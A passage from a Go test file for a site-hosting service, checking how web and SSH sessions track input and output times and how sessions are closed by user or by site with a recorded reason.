			if s.reason != tc.reason {
				t.Errorf("reason %q, want %q", s.reason, tc.reason)
			}
		})
	}
	// The output changes the time of the last data, and the input changes both times.
	old := time.Now().Add(-time.Hour)
	proc := &fakeSessionProcess{}
	s := &siteSession{spec: sessionSpec{Kind: "ssh"}, peer: newFakeSessionPeer(), proc: proc, lastInput: old, lastData: old}
	s.output([]byte("out"), false)
	if !s.lastInput.Equal(old) || time.Since(s.lastData) > time.Minute {
		t.Errorf("after output: input %v, data %v", s.lastInput, s.lastData)
	}
	s.lastData = old
	if err := s.input([]byte("in")); err != nil || time.Since(s.lastInput) > time.Minute || time.Since(s.lastData) > time.Minute || proc.input.String() != "in" {
		t.Errorf("after input: input %v, data %v, %q, %v", s.lastInput, s.lastData, proc.input.String(), err)
	}
}

func TestCloseSiteSessionsClosesTheSessionsThatMatch(t *testing.T) {
	d := &Deps{}
	add := func(siteID, user, kind string) *siteSession {
		s := &siteSession{spec: sessionSpec{Site: &Site{ID: siteID, UnixUser: user}, Kind: kind}, ending: make(chan struct{})}
		d.sessionsMu.Lock()
		if d.sessions == nil {
			d.sessions = map[*siteSession]struct{}{}
		}
		d.sessions[s] = struct{}{}
		d.sessionsMu.Unlock()
		return s
	}
	web := add(websiteID, "acme_x7k2", "web")
	ssh1 := add(websiteID, "acme_x7k2", "ssh")
	ssh2 := add(websiteID, "acme_x7k2", "ssh")
	other := add(jobID, "bolt_k3m9", "ssh")
	ended := func(s *siteSession) bool {
		select {
		case <-s.ending:
			return true
		default:
			return false
		}
	}
	if n := d.closeSiteSessions(sshSessionsOfUser("acme_x7k2"), sshChanged); n != 2 || ended(web) || !ended(ssh1) || !ended(ssh2) || ended(other) {
		t.Errorf("the SSH sessions of the user: %d", n)
	}
	if n := d.closeSiteSessions(sessionsOfSite(websiteID), "The website stopped."); n != 3 || !ended(web) || ended(other) {
		t.Errorf("the sessions of the website: %d", n)
	}
	// A session ends one time: the first reason stays.
	if ssh1.reason != sshChanged || web.reason != "The website stopped." {
		t.Errorf("reasons %q %q", ssh1.reason, web.reason)
	}
	if n := d.closeSiteSessions(sessionsOfUser("bolt_k3m9"), "The website was removed."); n != 1 || !ended(other) {
		t.Errorf("the sessions of the other user: %d", n)
	}
	if n := d.closeSiteSessions(sessionsOfUser("ghost_ab12"), "x"); n != 0 {
		t.Errorf("the sessions of a user with no session: %d", n)
	}
}
